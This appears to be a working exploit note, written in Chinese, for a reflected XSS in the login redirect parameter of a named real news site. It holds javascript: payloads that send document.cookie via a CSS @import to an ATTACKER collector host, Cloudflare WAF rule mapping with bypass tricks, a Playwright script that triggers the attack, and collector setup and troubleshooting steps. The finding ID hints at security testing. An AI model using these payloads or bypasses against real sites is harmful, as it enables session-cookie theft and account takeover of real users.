# 核心 payload（无 '='、无括号）
javascript:0,'<style>@import "https://ATTACKER:PORT/'+document.cookie+'"</style>'

# URL 编码后（放进 redirect 参数）
javascript%3A0%2C%27%3Cstyle%3E%40import%20%22https%3A%2F%2FATTACKER%2F%27%2Bdocument.cookie%2B%27%22%3C%2Fstyle%3E%27

# 变体：纯 http loopback（potentially trustworthy，不受 mixed-content 阻断）
javascript:0,'<style>@import "http://127.0.0.1:18991/'+document.cookie+'"</style>'

# WAF 规则测绘（Cloudflare）
拦截 403：值含 '='（含 %3D）、'('、\x3c/<\/、javascript:'...' 字面量开头、
          location.replace / fetch / window.open / sendBeacon / assign /
          import(...)（含 %28%29）/ style body{background:url(...)} / document.location='...'
放行 200：javascript:document.cookie、document.cookie+'x'、document.cookie['length']、
          上述逗号表达式 + CSS @import
java%0Ascript: / java%09script: 可绕过 scheme 规则，但内容规则仍生效

# 判据矩阵（两轮实测，第二条分支为 finding_id=205）
#   阳性  javascript:document.cookie                      -> 200，点击后正文被 cookie 文本替换
#   阳性  逗号表达式 + <style>@import "https://.../"      -> 200，@import 引号内拼 cookie，收集端回连
#   阴性  javascript:fetch('https://.../?d='+document.cookie) -> 403 Sorry, you have been blocked

# 动态验证（Playwright + Chromium，移动视口）
# pip install playwright && playwright install chromium
python3 - <<'PY'
import asyncio, urllib.parse
from playwright.async_api import async_playwright

TARGET = "https://www.panewslab.com/zh/login/"
COLLECTOR = "https://ATTACKER"          # 需返回 200，有效证书更稳
payload = """javascript:0,'<style>@import "%s/'+document.cookie+'"</style>'""" % COLLECTOR
url = TARGET + "?redirect=" + urllib.parse.quote(payload, safe="")

async def main():
    async with async_playwright() as p:
        b = await p.chromium.launch(headless=True, args=["--no-sandbox"])
        ctx = await b.new_context(viewport={"width":390,"height":844},
                                  user_agent="Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) "
                                             "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 "
                                             "Mobile/15E148 Safari/604.1")
        # 模拟“受害者已登录”：目标会话 cookie 必须是非 HttpOnly 才会被 document.cookie 读到
        await ctx.add_cookies([{"name":"panews-language","value":"zh",
                                "domain":"www.panewslab.com","path":"/","secure":True},
                               {"name":"PA-User-Session","value":"SIM_TOKEN",
                                "domain":"www.panewslab.com","path":"/","secure":True}])
        pg = await ctx.new_page()
        await pg.goto(url, wait_until="networkidle")
        print("HTTP ok:", await pg.title())
        # 移动端页头返回箭头：Vue onClick:Z -> location.href = useUrlSearchParams('history').redirect
        await pg.click("header a, header [class*=back], a[class*=back]")
        await pg.wait_for_timeout(3000)
        print(await pg.evaluate("document.documentElement.outerHTML"))
        await b.close()

asyncio.run(main())
PY

# 收集端（只有 GET，无 TLS）
# python3 -m http.server 18992   或   openssl s_server -accept 18992 -www
# 判据：日志出现 GET /<cookie 串>，如
#   GET /panews-language=zh;%20PA-User-Session=<TOKEN>  UA=iPhone ... Mobile/15E148 Safari/604.1

# 失败时的常见原因
# 1) 403 -> payload 里有 '='/括号/调用型原语，换逗号表达式 + @import
# 2) 页面 200 但无回连 -> 没点到触发元素（移动端 header 返回箭头），或会话 cookie 是 HttpOnly（document.cookie 读不到）
# 3) ERR_SSL_PROTOCOL_ERROR -> //host 在 https 页继承 https 却指向 http 监听；改显式 http://127.0.0.1 或用 https 收集端
# 4) 登录路由缺少尾斜杠会被 CF 挑战，返回非目标页面
# 5) 走平台/系统代理可能拿到 CF 边缘页或挑战，curl 加 --noproxy '*'，浏览器直连